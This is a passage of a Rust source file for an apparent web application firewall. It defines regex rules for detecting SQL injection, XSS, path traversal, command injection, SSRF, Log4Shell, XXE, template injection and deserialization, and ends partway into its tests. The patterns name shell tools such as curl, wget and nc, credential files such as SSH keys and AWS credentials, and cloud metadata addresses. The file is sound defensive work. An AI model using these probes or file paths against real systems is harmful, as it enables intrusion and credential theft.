// Copyright 2026 Rwx-G (Lorica)
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
// http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

use regex::Regex;
use serde::{Deserialize, Deserializer, Serialize, Serializer};

/// The severity scale every WAF rule is scored on, built-in and custom:
/// higher is more severe. A custom rule outside it is refused at the API.
pub const SEVERITY_SCALE: std::ops::RangeInclusive<u8> = 1..=5;

/// The severity a custom rule takes when it is created without one, on
/// [`SEVERITY_SCALE`]. The API applies it and the dashboard's rule
/// dialog starts from it (`route-bounds.generated.ts`).
pub const DEFAULT_CUSTOM_RULE_SEVERITY: u8 = 3;

/// Attack category aligned with OWASP CRS rule groups.
///
/// One name per category on every surface: [`RuleCategory::as_str`] is
/// what the event store, the metrics labels, the fleet telemetry and the
/// JSON of the API and the log sinks all carry. The serde impls below
/// are written by hand to that end; the derived `snake_case` renaming
/// they replace turned `SSRF` into `s_s_r_f` in JSON alone, which is
/// still read back (see [`std::str::FromStr`]) from events and peers
/// that predate the fix.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub enum RuleCategory {
    SqlInjection,
    Xss,
    PathTraversal,
    CommandInjection,
    ProtocolViolation,
    SSRF,
    LogInjection,
    XXE,
    IpBlocklist,
    SSTI,
    PrototypePollution,
}

impl RuleCategory {
    /// Every category, in declaration order: what a form offering a
    /// choice of category lists.
    pub const ALL: [RuleCategory; 11] = [
        Self::SqlInjection,
        Self::Xss,
        Self::PathTraversal,
        Self::CommandInjection,
        Self::ProtocolViolation,
        Self::SSRF,
        Self::LogInjection,
        Self::XXE,
        Self::IpBlocklist,
        Self::SSTI,
        Self::PrototypePollution,
    ];

    /// Stable string identifier for the category, suitable for logs,
    /// API payloads, and config files. Round-trips with the
    /// [`std::str::FromStr`] impl.
    pub fn as_str(&self) -> &'static str {
        match self {
            Self::SqlInjection => "sql_injection",
            Self::Xss => "xss",
            Self::PathTraversal => "path_traversal",
            Self::CommandInjection => "command_injection",
            Self::ProtocolViolation => "protocol_violation",
            Self::SSRF => "SSRF",
            Self::LogInjection => "log_injection",
            Self::XXE => "XXE",
            Self::IpBlocklist => "ip_blocklist",
            Self::SSTI => "SSTI",
            Self::PrototypePollution => "prototype_pollution",
        }
    }
}

impl std::str::FromStr for RuleCategory {
    type Err = String;
    fn from_str(s: &str) -> Result<Self, Self::Err> {
        match s {
            "sql_injection" => Ok(Self::SqlInjection),
            "xss" => Ok(Self::Xss),
            "path_traversal" => Ok(Self::PathTraversal),
            "command_injection" => Ok(Self::CommandInjection),
            "protocol_violation" => Ok(Self::ProtocolViolation),
            // `s_s_r_f`, `x_x_e` and `s_s_t_i` are what the derived
            // serde renaming wrote before 1.11.0, in the API, the log
            // sinks and the worker forwarding.
            "SSRF" | "ssrf" | "s_s_r_f" => Ok(Self::SSRF),
            "log_injection" => Ok(Self::LogInjection),
            "XXE" | "xxe" | "x_x_e" => Ok(Self::XXE),
            "ip_blocklist" => Ok(Self::IpBlocklist),
            "SSTI" | "ssti" | "s_s_t_i" => Ok(Self::SSTI),
            "prototype_pollution" => Ok(Self::PrototypePollution),
            other => Err(format!("unknown rule category: {other}")),
        }
    }
}

impl Serialize for RuleCategory {
    fn serialize<S: Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        serializer.serialize_str(self.as_str())
    }
}

impl<'de> Deserialize<'de> for RuleCategory {
    fn deserialize<D: Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let name = String::deserialize(deserializer)?;
        name.parse().map_err(serde::de::Error::custom)
    }
}

/// A single WAF rule with a precompiled regex pattern.
///
/// Built-in rules use a `'static` description and a CRS-style numeric
/// `id` (e.g. `942100` for SQLi via UNION). The `pattern` is compiled
/// once at startup and reused for every request.
pub struct WafRule {
    /// Unique rule ID (CRS-style numbering).
    pub id: u32,
    /// Human-readable description.
    pub description: &'static str,
    /// Attack category.
    pub category: RuleCategory,
    /// Precompiled regex pattern.
    pub pattern: Regex,
    /// Severity score on [`SEVERITY_SCALE`], higher = more severe.
    pub severity: u8,
}

impl WafRule {
    /// Whether this rule should be evaluated during body scanning.
    /// Path-specific rules (path traversal, sensitive file access, protocol
    /// violations) are skipped for body content to avoid false positives
    /// on CMS articles, JSON payloads, and form submissions.
    pub fn applies_to_body(&self) -> bool {
        !matches!(
            self.category,
            RuleCategory::PathTraversal | RuleCategory::ProtocolViolation
        )
    }
}

impl std::fmt::Debug for WafRule {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("WafRule")
            .field("id", &self.id)
            .field("description", &self.description)
            .field("category", &self.category)
            .field("severity", &self.severity)
            .finish()
    }
}

/// A WAF rule scoped to one or more named request headers.
///
/// The pattern is matched against the header VALUE only - never
/// against the `name: value` concatenation. Used for rules that
/// need to interpret the value of a specific header (e.g. CRS
/// 920140 for `Transfer-Encoding: chunked, chunked` smuggling, or
/// CRS 920120 for shell metacharacters in trusted-proxy headers).
///
/// v1.5.1 audit H-3 : the original CRS-derived patterns for these
/// rules included the header name (`(?i)transfer-encoding\s*:.*chunked.*chunked`)
/// expecting to match `name: value` strings, but Pingora's HTTP
/// parser pre-splits headers into `(name, value)` tuples before
/// the WAF sees them - the value never carries the name, so the
/// rules were inert. Moving them into a dedicated header-scoped
/// type with value-only patterns and a name allow-list restores
/// the protection.
pub struct HeaderScopedRule {
    /// Unique rule ID (CRS-style numbering, shared namespace with `WafRule`).
    pub id: u32,
    /// Human-readable description.
    pub description: &'static str,
    /// Attack category.
    pub category: RuleCategory,
    /// Precompiled regex pattern, applied to the header VALUE only.
    pub pattern: Regex,
    /// Severity score on [`SEVERITY_SCALE`], higher = more severe.
    pub severity: u8,
    /// Header names this rule applies to (case-insensitive,
    /// lowercase), or [`METHOD_FIELD`] or [`PATH_FIELD`]. Multi-element when the same protection applies
    /// to several similarly-shaped headers (e.g. the trio
    /// `x-forwarded-host` / `x-original-url` / `x-rewrite-url`
    /// for proxy-header-injection detection).
    pub target_headers: &'static [&'static str],
    /// Given what the first group of `pattern` captured, whether the
    /// match is no violation after all: what a pattern cannot say, such
    /// as a name outside a list.
    pub spares: Option<fn(&str) -> bool>,
}

impl HeaderScopedRule {
    /// What of `value` breaks this rule, if anything does.
    pub fn violation<'v>(&self, value: &'v str) -> Option<&'v str> {
        let Some(spares) = self.spares else {
            return self.pattern.find(value).map(|found| found.as_str());
        };
        self.pattern
            .captures_iter(value)
            .filter(|captures| !captures.get(1).is_some_and(|name| spares(name.as_str())))
            .find_map(|captures| captures.get(0))
            .map(|found| found.as_str())
    }
}

impl std::fmt::Debug for HeaderScopedRule {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("HeaderScopedRule")
            .field("id", &self.id)
            .field("description", &self.description)
            .field("category", &self.category)
            .field("severity", &self.severity)
            .field("target_headers", &self.target_headers)
            .finish()
    }
}

/// The name a caller passes the request method under, among the headers
/// it hands [`crate::engine::WafEngine::evaluate`], for the rules on it.
pub const METHOD_FIELD: &str = ":method";

/// The name of the request path among the fields a [`HeaderScopedRule`]
/// targets, for the rules on what is asked for rather than on a payload:
/// the same text in a query, a header or a body is a mention of it. The
/// engine supplies the field itself, percent-decoded.
pub const PATH_FIELD: &str = ":path";

/// The rule on a body whose encoding hides it from the other rules,
/// declared in its `Content-Type` or in the body itself.
pub(crate) const UNREADABLE_ENCODING_RULE: u32 = 920160;

/// A built-in pattern, compiled with ASCII word boundaries, digits and
/// word characters. What the rules look for is ASCII, and a Unicode `\b`
/// takes the engine off its fast path on any value that is not.
fn rule_regex(pattern: &str) -> Regex {
    let ascii = pattern
        .replace(r"\b", r"(?-u:\b)")
        .replace(r"\d", "[0-9]")
        .replace(r"\w", "[0-9A-Za-z_]");
    Regex::new(&ascii).expect("a built-in WAF pattern is a constant and compiles")
}

/// A compiled set of WAF rules ready for evaluation.
///
/// Built once at engine startup via [`RuleSet::default_crs`] and held
/// immutable for the lifetime of the [`crate::engine::WafEngine`];
/// per-rule enable/disable state lives separately on the engine so
/// the compiled regexes can be shared without locking.
pub struct RuleSet {
    rules: Vec<WafRule>,
    /// Rules that apply only when scanning a specific named header.
    /// Held separately from `rules` because their dispatch needs
    /// the header name as well as the value (v1.5.1 audit H-3).
    header_scoped: Vec<HeaderScopedRule>,
}

impl RuleSet {
    /// Build the default OWASP CRS-inspired ruleset.
    ///
    /// Compiles every built-in regex pattern. Panics at startup if any
    /// pattern is malformed - the patterns are constants vetted in
    /// tests, so this is treated as a programming error rather than a
    /// runtime condition.
    pub fn default_crs() -> Self {
        let rules = vec![
            // --- SQL Injection (CRS 942xxx) ---
            WafRule {
                id: 942100,
                description: "SQL injection via UNION keyword",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(r"(?i)\bunion\b[\s/\*]+\b(select|all)\b"),
                severity: 5,
            },
            WafRule {
                id: 942110,
                description: "SQL injection via comment sequence",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(r"(?i)('|%27)\s*(--|#|/\*)"),
                severity: 4,
            },
            WafRule {
                id: 942120,
                description: "SQL injection via OR/AND with comparison",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(r"(?i)\b(or|and)\b\s+\d+\s*=\s*\d+"),
                severity: 5,
            },
            WafRule {
                id: 942130,
                description: "SQL injection via common functions",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(
                    r"(?i)\b(sleep|benchmark|waitfor|delay|load_file|into\s+outfile|into\s+dumpfile)\b\s*\(",
                ),
                severity: 5,
            },
            WafRule {
                id: 942140,
                description: "SQL injection via DROP/ALTER/TRUNCATE",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(
                    r"(?i)\b(drop|alter|truncate|create)\b\s+\b(table|database|index|view)\b",
                ),
                severity: 5,
            },
            WafRule {
                id: 942150,
                description: "SQL injection via stacked queries",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(r"(?i);\s*\b(select|insert|update|delete|drop|alter)\b"),
                severity: 4,
            },
            // --- XSS (CRS 941xxx) ---
            WafRule {
                id: 941100,
                description: "XSS via script tag",
                category: RuleCategory::Xss,
                pattern: rule_regex(r"(?i)<\s*script[\s>]"),
                severity: 5,
            },
            WafRule {
                id: 941110,
                description: "XSS via event handler attribute",
                category: RuleCategory::Xss,
                pattern: rule_regex(
                    r"(?i)\bon(error|load|click|mouse\w+|focus|blur|submit|change|key\w+)\s*=",
                ),
                severity: 4,
            },
            WafRule {
                id: 941120,
                description: "XSS via javascript: URI scheme",
                category: RuleCategory::Xss,
                pattern: rule_regex(r"(?i)javascript\s*:"),
                severity: 5,
            },
            WafRule {
                id: 941130,
                description: "XSS via data: URI with script content",
                category: RuleCategory::Xss,
                pattern: rule_regex(r"(?i)data\s*:\s*text/html"),
                severity: 4,
            },
            WafRule {
                id: 941140,
                description: "XSS via iframe/object/embed tag",
                category: RuleCategory::Xss,
                pattern: rule_regex(r"(?i)<\s*(iframe|object|embed|applet)[\s>]"),
                severity: 4,
            },
            WafRule {
                id: 941150,
                description: "XSS via SVG onload",
                category: RuleCategory::Xss,
                pattern: rule_regex(r"(?i)<\s*svg[^>]*\bonload\s*="),
                severity: 4,
            },
            // --- Path Traversal (CRS 930xxx) ---
            WafRule {
                id: 930100,
                description: "Path traversal via dot-dot-slash",
                category: RuleCategory::PathTraversal,
                pattern: rule_regex(r"(\.\./|\.\.\\|%2e%2e[/\\%]|%252e%252e)"),
                severity: 5,
            },
            WafRule {
                id: 930110,
                description: "Path traversal via sensitive file access",
                category: RuleCategory::PathTraversal,
                pattern: rule_regex(
                    r"(?i)/(etc/(passwd|shadow|hosts)|proc/self|\.env|\.git/config|wp-config\.php)",
                ),
                severity: 5,
            },
            WafRule {
                id: 930120,
                description: "Path traversal via null byte injection",
                category: RuleCategory::PathTraversal,
                pattern: rule_regex(r"(%00|\\x00|\x00)"),
                severity: 5,
            },
            // --- Command Injection (CRS 932xxx) ---
            WafRule {
                id: 932100,
                description: "OS command injection via shell operators",
                category: RuleCategory::CommandInjection,
                pattern: rule_regex(
                    // Not followed by `=`: `&id=5` and a cookie named
                    // `id` are ordinary, `x&id` and `; id -u` are not.
                    r#"[;&|`]\s*(cat|ls|id|whoami|wget|curl|nc|bash|sh|python|perl|ruby|php)(\s*$|\s+[^\s=|&;,]|[;&|`<>()'"$])"#,
                ),
                severity: 5,
            },
            WafRule {
                id: 932110,
                description: "OS command injection via backtick/subshell",
                category: RuleCategory::CommandInjection,
                pattern: rule_regex(r"(`[^`]+`|\$\([^)]+\))"),
                severity: 4,
            },
            // --- Protocol Violations (CRS 920xxx) ---
            // Rule 920100 ("invalid content-length") moved to
            // `header_scoped` below (v1.5.1 audit H-3) - the
            // original pattern looked for `content-length:` inside
            // the value and was inert against tuple-split headers.
            WafRule {
                id: 920110,
                description: "CRLF injection via encoded line break",
                category: RuleCategory::ProtocolViolation,
                pattern: rule_regex(r"(%0d%0a|%0d|%0a|\r\n)"),
                severity: 4,
            },
            // --- SSRF (CRS 934xxx) ---
            WafRule {
                id: 934100,
                description: "SSRF via cloud metadata endpoint",
                category: RuleCategory::SSRF,
                pattern: rule_regex(
                    r"(?i)(169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200)",
                ),
                severity: 5,
            },
            WafRule {
                id: 934110,
                description: "SSRF via localhost/loopback access",
                category: RuleCategory::SSRF,
                pattern: rule_regex(
                    r"(?i)(https?://(localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\]|0x7f))",
                ),
                severity: 5,
            },
            WafRule {
                id: 934120,
                description: "SSRF via dangerous URI scheme",
                category: RuleCategory::SSRF,
                pattern: rule_regex(r"(?i)(file|gopher|dict|ftp|ldap|tftp)://"),
                severity: 5,
            },
            WafRule {
                id: 934130,
                description: "SSRF via internal network range",
                category: RuleCategory::SSRF,
                pattern: rule_regex(
                    r"(?i)https?://(10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3})[:/]",
                ),
                severity: 4,
            },
            // --- Log4Shell / JNDI Injection (CRS 944xxx) ---
            WafRule {
                id: 944100,
                description: "Log4Shell JNDI injection",
                category: RuleCategory::LogInjection,
                pattern: rule_regex(r"(?i)\$\{(\$\{.*\}|jndi|lower|upper|env|sys|date|java).*[:/]"),
                severity: 5,
            },
            WafRule {
                id: 944110,
                description: "Log4Shell JNDI protocol lookup",
                category: RuleCategory::LogInjection,
                pattern: rule_regex(
                    r"(?i)jndi\s*:\s*(ldap|ldaps|rmi|dns|iiop|corba|nds|http)s?\s*:",
                ),
                severity: 5,
            },
            // --- XXE (CRS 936xxx) ---
            WafRule {
                id: 936100,
                description: "XXE via DOCTYPE/ENTITY declaration",
                category: RuleCategory::XXE,
                pattern: rule_regex(r"(?i)<!\s*(DOCTYPE|ENTITY)[^>]*(SYSTEM|PUBLIC)"),
                severity: 5,
            },
            WafRule {
                id: 936110,
                description: "XXE via XML external entity reference",
                category: RuleCategory::XXE,
                pattern: rule_regex(r#"(?i)<!ENTITY\s+\S+\s+SYSTEM\s+['"]"#),
                severity: 5,
            },
            // --- SSTI (Server-Side Template Injection, 948xxx) ---
            WafRule {
                id: 948100,
                description: "SSTI via Jinja2/Twig template syntax",
                category: RuleCategory::SSTI,
                pattern: rule_regex(
                    r"(?i)\{\{.*?(__|config|request|self|cycler|joiner|lipsum|namespace)\b",
                ),
                severity: 5,
            },
            WafRule {
                id: 948110,
                description: "SSTI via ERB/JSP/EL expression",
                category: RuleCategory::SSTI,
                pattern: rule_regex(r"(?i)(#\{|<%=?|<\?=)\s*.*?(exec|system|Runtime|Process)"),
                severity: 4,
            },
            // --- Prototype Pollution (949xxx) ---
            WafRule {
                id: 949100,
                description: "Prototype pollution via __proto__ or constructor.prototype",
                category: RuleCategory::PrototypePollution,
                pattern: rule_regex(
                    r#"(?i)(__proto__|constructor\s*\[\s*["']prototype["']\]|prototype\s*\.\s*(constructor|polluted))"#,
                ),
                severity: 4,
            },
            // --- Additional SSRF evasion ---
            WafRule {
                id: 934140,
                description: "GraphQL introspection probe",
                category: RuleCategory::SSRF,
                pattern: rule_regex(r"(?i)\{\s*__schema\s*\{|\bintrospectionQuery\b|\b__type\s*\("),
                severity: 3,
            },
            WafRule {
                id: 934150,
                description: "SSRF via octal/hex/decimal IP encoding",
                category: RuleCategory::SSRF,
                pattern: rule_regex(
                    r"(?i)https?://(0177\.0+\.0+\.0*1|0x7f[0-9a-f]*|2130706433|017700000001)\b",
                ),
                severity: 5,
            },
            // --- Additional Command Injection evasion ---
            WafRule {
                id: 932120,
                description: "Command injection evasion via IFS or decode pipeline",
                category: RuleCategory::CommandInjection,
                pattern: rule_regex(r"(?i)\$\{IFS\}|\bIFS=|\b(printf|xxd|base64)\b\s+.*\|"),
                severity: 4,
            },
            // --- Additional Protocol Violations ---
            // Rule 920120 ("header injection via trusted proxy
            // headers") moved to `header_scoped` below (v1.5.1
            // audit H-3) - the original pattern looked for the
            // header name inside the value and was inert.
            WafRule {
                id: 920130,
                description: "Open redirect via URL-encoded external redirect",
                category: RuleCategory::ProtocolViolation,
                pattern: rule_regex(
                    r"(?i)(redirect|url|next|return|goto|dest)\s*=\s*https?%3a%2f%2f",
                ),
                severity: 3,
            },
            // --- Spring4Shell / Java EL (944xxx) ---
            WafRule {
                id: 944120,
                description: "Java Expression Language / Spring4Shell RCE",
                category: RuleCategory::LogInjection,
                pattern: rule_regex(
                    r"(?i)(class\.module\.classLoader|springframework\.beans\.factory|java\.lang\.Runtime)",
                ),
                severity: 5,
            },
            // --- Additional SQL Injection (modern DBs) ---
            WafRule {
                id: 942160,
                description: "SQL injection via XML/JSON database functions",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(
                    r"(?i)\b(extractvalue|updatexml|xmltype|json_keys|json_extract)\b\s*\(",
                ),
                severity: 4,
            },
            // --- SQL Injection: auth bypass & evasion ---
            WafRule {
                id: 942170,
                description: "SQL injection via authentication bypass",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(
                    // A quoted operand only when it is compared: `'a' or 'b'`
                    // is prose.
                    r"(?i)('|%27)\s*(or|and)\s*(('|%27)[^']{0,64}('|%27)\s*(=|<|>|like\b)|\d+\s*=\s*\d+|true\b|1\s*--)",
                ),
                severity: 5,
            },
            WafRule {
                id: 942180,
                description: "SQL injection via information schema reconnaissance",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(
                    r"(?i)\b(information_schema|sys\.(tables|columns|objects)|pg_catalog|pg_tables|sqlite_master|mysql\.user)\b",
                ),
                severity: 4,
            },
            WafRule {
                id: 942190,
                description: "SQL injection via CHAR/CONCAT/HEX encoding evasion",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(r"(?i)\b(char|chr|concat|concat_ws|hex|unhex|conv)\s*\(\s*\d+"),
                severity: 4,
            },
            // --- NoSQL Injection ---
            WafRule {
                id: 942200,
                description: "NoSQL injection via MongoDB operators",
                category: RuleCategory::SqlInjection,
                pattern: rule_regex(
                    // The operators that are words elsewhere only as a key.
                    r#"(?i)(\$(?:ne|gt|lt|gte|lte|where)\b|(?:^|["'\[{&])\s*\$(?:eq|in|nin|regex|exists|or|and|not|nor)\b)"#,
                ),
                severity: 5,
            },
            // --- Additional XSS ---
            WafRule {
                id: 941160,
                description: "XSS via JavaScript eval/constructor execution",
                category: RuleCategory::Xss,
                pattern: rule_regex(
                    r#"(?i)\b(eval|settimeout|setinterval)\s*\(|\b(function|constructor)\s*\(\s*['"`]"#,
                ),
                severity: 5,
            },
            WafRule {
                id: 941170,
                description: "XSS via base64 obfuscated payload",
                category: RuleCategory::Xss,
                pattern: rule_regex(
                    // Only the types a browser runs script from: an image
                    // as a data URL is what an avatar upload posts.
                    r"(?i)\b(atob|btoa)\s*\(|data\s*:\s*[a-z]+/[^;,]*(html|xml|script)[^,]{0,64};\s*base64\s*,",
                ),
                severity: 4,
            },
            // --- Backup/sensitive file access ---
            WafRule {
                id: 930130,
                description: "Backup or sensitive file access",
                category: RuleCategory::PathTraversal,
                pattern: rule_regex(
                    // What an editor or a dump leaves behind. An archive, a
                    // log or a configuration file is a download too.
                    r"(?i)\.(bak|old|orig|swp|swo|sql)(\.(gz|bz2|xz|zst|zip|7z))?\s*$",
                ),
                severity: 5,
            },
            // --- Windows command injection ---
            WafRule {
                id: 932130,
                description: "Command injection via PowerShell/Windows binaries",
                category: RuleCategory::CommandInjection,
                pattern: rule_regex(
                    // The bare names are words, and PowerShell names itself in
                    // its User-Agent.
                    r"(?i)\bcmd\.exe\b|\b(powershell|pwsh|certutil|bitsadmin|mshta|wscript|cscript|regsvr32|rundll32)(\.exe\b|\s+([-/]|\S+\.(dll|js|vbs|ps1|hta)\b|(https?|javascript|vbscript):))",
                ),
                severity: 5,
            },
            // --- HTTP request smuggling ---
            // Rule 920140 ("Transfer-Encoding manipulation") moved
            // to `header_scoped` below (v1.5.1 audit H-3) - the
            // original pattern looked for `transfer-encoding:`
            // inside the value and was inert.
            // --- Scanner/bot detection ---
            WafRule {
                id: 913100,
                description: "Automated scanner/attack tool detected",
                category: RuleCategory::ProtocolViolation,
                pattern: rule_regex(
                    // `httpx` alone is a Python HTTP client, `nuclei` a word.
                    r"(?i)(nikto|sqlmap|nmap|masscan|dirbuster|gobuster|feroxbuster|nuclei\s+-\s+open-source|projectdiscovery/|wpscan|acunetix|nessus|burp\s?suite|zgrab|metasploit|wfuzz|havij|openvas)",
                ),
                severity: 3,
            },
            // --- Deserialization attacks ---
            WafRule {
                id: 944130,
                description: "PHP/Java deserialization attack",
                category: RuleCategory::LogInjection,
                pattern: rule_regex(
                    // The marker of a serialized Java object is base64, where
                    // case counts.
                    r#"(?i)(O:\d+:"[^"]+"|\b(?-i:rO0ABX)|\baced0005|java\.lang\.(ProcessBuilder|Runtime)|php://input|php://filter)"#,
                ),
                severity: 5,
            },
        ];

        // Header-scoped rules (v1.5.1 audit H-3). Patterns match the
        // header VALUE only ; dispatch is gated by `target_headers`
        // against the request's actual header names. Rule IDs match
        // the original CRS-derived numbering so operator-side
        // disable/enable lists keep working unchanged.
        let header_scoped = vec![
            HeaderScopedRule {
                id: 920100,
                description: "HTTP request smuggling via invalid Content-Length",
                category: RuleCategory::ProtocolViolation,
                // Valid Content-Length is decimal digits only
                // (RFC 9110). Any other character in the value
                // is a smuggling indicator (negative, hex, comma-
                // list, mixed CL+TE relay confusion). Allow
                // surrounding whitespace.
                pattern: Regex::new(r"^\s*$|[^0-9 \t]")
                    .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 5,
                target_headers: &["content-length"],
                spares: None,
            },
            HeaderScopedRule {
                id: 920120,
                description: "Header injection via trusted proxy headers",
                category: RuleCategory::ProtocolViolation,
                // Shell metacharacters / HTML brackets in the value
                // of a trusted-proxy header strongly suggest an
                // attacker is trying to inject through to a backend
                // that trusts these headers blindly.
                pattern: Regex::new(r"[;&|<>]")
                    .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 3,
                target_headers: &["x-forwarded-host", "x-original-url", "x-rewrite-url"],
                spares: None,
            },
            HeaderScopedRule {
                id: 920140,
                description: "HTTP request smuggling via Transfer-Encoding manipulation",
                category: RuleCategory::ProtocolViolation,
                // `chunked` listed twice in the same TE value is
                // the canonical TE-TE smuggling shape. Pingora's
                // httparse already rejects most CL+TE crossings at
                // the parser level, so this is a belt-and-suspenders
                // catch for the parser-tolerated edge.
                pattern: Regex::new(r"(?i)chunked.*chunked")
                    .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 5,
                target_headers: &["transfer-encoding"],
                spares: None,
            },
            HeaderScopedRule {
                id: 920150,
                description: "Dangerous HTTP method (TRACE, TRACK, CONNECT or DEBUG)",
                category: RuleCategory::ProtocolViolation,
                pattern: Regex::new(r"^(TRACE|TRACK|CONNECT|DEBUG)$")
                    .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 3,
                target_headers: &[METHOD_FIELD],
                spares: None,
            },
            HeaderScopedRule {
                id: 930140,
                description: "Version control or credential file access",
                category: RuleCategory::PathTraversal,
                // Backends merge `//` and `/./`, which reach the rules as
                // sent. A repository served by name (`/team/app.git/info/refs`)
                // has no slash before `.git`.
                pattern: Regex::new(
                    r"(?i)/\.(git|svn|hg|bzr)/|/\.(aws/(\.?/)*credentials|ssh/(\.?/)*(id_(rsa|dsa|ecdsa|ed25519)|authorized_keys)|htpasswd|netrc|pgpass|git-credentials)$",
                )
                .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 5,
                target_headers: &[PATH_FIELD],
                spares: None,
            },
            HeaderScopedRule {
                id: 913110,
                description: "Vulnerability scanner probe for a known exposed file",
                category: RuleCategory::ProtocolViolation,
                // Only what no site is visited for, a WordPress one
                // included: its login page, `xmlrpc.php` and `wp-admin` are
                // in use there and stay out. PHP runs `x.php/anything` as
                // `x.php`.
                pattern: Regex::new(
                    r"(?is)/wp-includes/(\.?/)*wlwmanifest\.xml$|/phpunit/(.*/)?eval-stdin\.php(/|$)|/_ignition/(\.?/)*execute-solution/?$|/(boaform|gponform)/|/hnap1/?$",
                )
                .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 3,
                target_headers: &[PATH_FIELD],
                spares: None,
            },
            HeaderScopedRule {
                id: UNREADABLE_ENCODING_RULE,
                description: "Request body in an encoding the WAF cannot read",
                category: RuleCategory::ProtocolViolation,
                pattern: Regex::new(r#"(?i)charset\s*=\s*["']?([^"';,\s]*)"#)
                    .expect("CRS pattern is a compile-time constant and compiles"),
                severity: 4,
                target_headers: &["content-type"],
                spares: Some(crate::body_text::charset_is_readable),
            },
        ];

        Self {
            rules,
            header_scoped,
        }
    }

    /// Return a reference to all general (field-agnostic) rules.
    ///
    /// Header-scoped rules are returned separately via
    /// [`Self::header_scoped`] - both vectors together form the
    /// complete ruleset visible to operators.
    pub fn rules(&self) -> &[WafRule] {
        &self.rules
    }

    /// Return a reference to all header-scoped rules.
    ///
    /// These rules dispatch on header NAME and match against
    /// header VALUE only (v1.5.1 audit H-3).
    pub fn header_scoped(&self) -> &[HeaderScopedRule] {
        &self.header_scoped
    }

    /// Return the total number of rules across all categories
    /// (general + header-scoped).
    pub fn len(&self) -> usize {
        self.rules.len() + self.header_scoped.len()
    }

    /// Return true if there are no rules at all.
    pub fn is_empty(&self) -> bool {
        self.rules.is_empty() && self.header_scoped.is_empty()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A position per variant, by an exhaustive match: a new variant
    /// does not compile until it gets one, and then
    /// [`every_category_is_in_all`] fails until `ALL` lists it.
    fn position(category: &RuleCategory) -> usize {
        match category {
            RuleCategory::SqlInjection => 0,
            RuleCategory::Xss => 1,
            RuleCategory::PathTraversal => 2,
            RuleCategory::CommandInjection => 3,
            RuleCategory::ProtocolViolation => 4,
            RuleCategory::SSRF => 5,
            RuleCategory::LogInjection => 6,
            RuleCategory::XXE => 7,
            RuleCategory::IpBlocklist => 8,
            RuleCategory::SSTI => 9,
            RuleCategory::PrototypePollution => 10,
        }
    }

    #[test]
    fn every_category_is_in_all() {
        for (index, category) in RuleCategory::ALL.iter().enumerate() {
            assert_eq!(position(category), index, "{category:?}");
        }
    }

    /// The JSON name is the one the store and the metrics use, and a
    /// name an older node or row carries still decodes.
    #[test]
    fn the_wire_name_is_as_str_and_the_legacy_names_still_decode() {
        for category in RuleCategory::ALL {
            let json = serde_json::to_string(&category).expect("serialize");
            assert_eq!(json, format!("\"{}\"", category.as_str()));
            let back: RuleCategory = serde_json::from_str(&json).expect("deserialize");
            assert_eq!(back, category);
        }
        for (legacy, category) in [
            ("s_s_r_f", RuleCategory::SSRF),
            ("x_x_e", RuleCategory::XXE),
            ("s_s_t_i", RuleCategory::SSTI),
        ] {
            let back: RuleCategory =
                serde_json::from_str(&format!("\"{legacy}\"")).expect("legacy name");
            assert_eq!(back, category);
        }
        assert!(serde_json::from_str::<RuleCategory>("\"nope\"").is_err());
    }

    #[test]
    fn test_default_crs_loads() {
        let rs = RuleSet::default_crs();
        assert!(!rs.is_empty());
        assert!(rs.len() >= 15);
    }

    /// The scale the API holds custom rules to is the one the built-in
    /// rules are scored on.
    #[test]
    fn every_builtin_severity_is_on_the_scale() {
        let rs = RuleSet::default_crs();
        for rule in rs.rules() {
            assert!(SEVERITY_SCALE.contains(&rule.severity), "rule {}", rule.id);
        }
        for rule in rs.header_scoped() {
            assert!(SEVERITY_SCALE.contains(&rule.severity), "rule {}", rule.id);
        }
    }

    #[test]
    fn the_default_custom_rule_severity_is_on_the_scale() {
        assert!(SEVERITY_SCALE.contains(&DEFAULT_CUSTOM_RULE_SEVERITY));
    }

    #[test]
    fn test_rule_categories_present() {
        let rs = RuleSet::default_crs();
        let categories: std::collections::HashSet<_> =
            rs.rules().iter().map(|r| r.category.clone()).collect();
        assert!(categories.contains(&RuleCategory::SqlInjection));
        assert!(categories.contains(&RuleCategory::Xss));
        assert!(categories.contains(&RuleCategory::PathTraversal));
        assert!(categories.contains(&RuleCategory::CommandInjection));
        assert!(categories.contains(&RuleCategory::ProtocolViolation));
        assert!(categories.contains(&RuleCategory::SSRF));
        assert!(categories.contains(&RuleCategory::LogInjection));
        assert!(categories.contains(&RuleCategory::XXE));
        assert!(categories.contains(&RuleCategory::SSTI));
        assert!(categories.contains(&RuleCategory::PrototypePollution));
    }

    // --- SQL Injection detection ---

    #[test]
    fn test_sqli_union_select() {
